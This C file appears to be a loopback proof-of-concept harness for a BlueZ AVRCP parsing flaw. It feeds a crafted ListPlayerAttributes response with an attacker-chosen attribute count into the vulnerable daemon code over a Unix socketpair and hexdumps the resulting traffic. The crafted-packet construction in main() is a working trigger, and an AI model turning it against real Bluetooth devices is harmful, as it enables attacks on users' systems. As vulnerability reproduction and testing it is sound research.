/* Loopback experiment for CVE-2026-85218.
 *
 * The whole pinned v5.87 profiles/audio/avrcp.c is included verbatim. Its
 * transport calls go through the upstream unit/avctp.c implementation over an
 * AF_UNIX SOCK_SEQPACKET socketpair: the crafted response is written into one
 * end, AVCTP decodes it and dispatches to the vulnerable static callback, and
 * the outbound GetCurrentPlayerValue request is read back from the same pair.
 * No Bluetooth adapter, HCI, BR/EDR, D-Bus or bluetoothd process is used.
 */
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

#include <sys/uio.h>

/* The daemon header and unit/avctp.h declare incompatible callback typedefs,
 * so include the pinned daemon file first and declare only the two unit AVCTP
 * entry points this driver needs. */
#include "../src/avrcp-v587.c"

struct avctp *avctp_new(int fd, size_t imtu, size_t omtu, uint16_t version);
typedef gboolean (*unit_rsp_cb)(struct avctp *session, uint8_t code,
				uint8_t subunit, uint8_t *operands,
				size_t operand_count, void *user_data);
int avctp_send_vendor_req(struct avctp *session, uint8_t code,
				uint8_t subunit, const struct iovec *iov,
				int iov_cnt, unit_rsp_cb func, void *user_data);

static avctp_rsp_cb daemon_rsp_func;
static void *daemon_rsp_ud;

/* unit/avctp.c calls response callbacks without a transaction argument;
 * the pinned daemon parser expects one. It ignores its value. */
static gboolean unit_rsp_bridge(struct avctp *session, uint8_t code,
				uint8_t subunit, uint8_t *operands,
				size_t operand_count, void *user_data)
{
	(void) user_data;
	return daemon_rsp_func(session, code, subunit, 0, operands,
							operand_count, daemon_rsp_ud);
}

/* Upstream daemon helper (profiles/audio/avctp.c:1840) rebuilt over the real
 * unit AVCTP request path so the outbound request traverses the transport. */
int avctp_send_vendordep_req(struct avctp *session, uint8_t code,
				uint8_t subunit, uint8_t *operands,
				size_t operand_count,
				avctp_rsp_cb func, void *user_data)
{
	struct iovec iov;

	iov.iov_base = operands;
	iov.iov_len = operand_count;
	daemon_rsp_func = func;
	daemon_rsp_ud = user_data;
	return avctp_send_vendor_req(session, code, subunit, &iov, 1,
							unit_rsp_bridge, NULL);
}

static uint8_t reply[1024];
static size_t reply_len;
static int peer_fd;
static GMainLoop *loop;

static void hexdump(const char *tag, uint8_t *buf, size_t len)
{
	size_t i;

	printf("%s len=%zu bytes=", tag, len);
	for (i = 0; i < len; i++)
		printf("%02x", buf[i]);
	printf("\n");
	fflush(stdout);
}

/* Capture every packet arriving at the peer end: first the ListPlayerAttributes
 * command, then whatever the vulnerable parser sends back. */
static gboolean drain(gpointer user_data)
{
	uint8_t buf[2048];
	ssize_t n;

	while ((n = recv(peer_fd, buf, sizeof(buf), MSG_DONTWAIT)) > 0)
		hexdump("WIRE_OUT", buf, (size_t) n);

	return TRUE;
}

static gboolean inject(gpointer user_data)
{
	ssize_t n;

	n = write(peer_fd, reply, reply_len);
	if (n != (ssize_t) reply_len) {
		printf("WRITE_FAILED n=%zd expected=%zu errno=%d\n",
							n, reply_len, errno);
		exit(2);
	}
	hexdump("WIRE_IN", reply, reply_len);
	return FALSE;
}

static gboolean done(gpointer user_data)
{
	g_main_loop_quit(loop);
	return FALSE;
}

int main(int argc, char **argv)
{
	size_t n = argc > 1 ? strtoul(argv[1], NULL, 0) : 128;
	int sv[2];
	struct avctp *transport;
	struct avrcp session;
	size_t i, pos;

	memset(reply, 0, sizeof(reply));
	/* AVCTP response for transaction 0, AVC STABLE / panel / vendor-dep. */
	reply[0] = 0x02;
	reply[1] = 0x11;
	reply[2] = 0x0e;
	reply[3] = 0x0c;
	reply[4] = 0x48;
	reply[5] = 0x00;
	reply[6] = 0x00; reply[7] = 0x19; reply[8] = 0x58;
	reply[9] = AVRCP_LIST_PLAYER_ATTRIBUTES;
	reply[10] = AVRCP_PACKET_TYPE_SINGLE;
	reply[11] = (uint8_t) ((1 + n) >> 8);
	reply[12] = (uint8_t) (1 + n);
	reply[13] = (uint8_t) n;
	for (i = 0; i < n; i++)
		reply[14 + i] = (uint8_t) (1 + i % 4);
	reply_len = 14 + n;

	if (socketpair(AF_UNIX, SOCK_SEQPACKET | SOCK_CLOEXEC, 0, sv) < 0) {
		perror("socketpair");
		return 2;
	}

	transport = avctp_new(sv[0], 672, 672, 0x0100);
	memset(&session, 0, sizeof(session));
	session.conn = transport;
	peer_fd = sv[1];

	printf("LOOPBACK count=%zu\n", n);
	avrcp_list_player_attributes(&session);

	loop = g_main_loop_new(NULL, FALSE);
	g_timeout_add(20, drain, NULL);
	g_timeout_add(80, inject, NULL);
	g_timeout_add(300, done, NULL);
	g_main_loop_run(loop);

	printf("PARSER_PATH_DONE count=%zu\n", n);
	return 0;
}
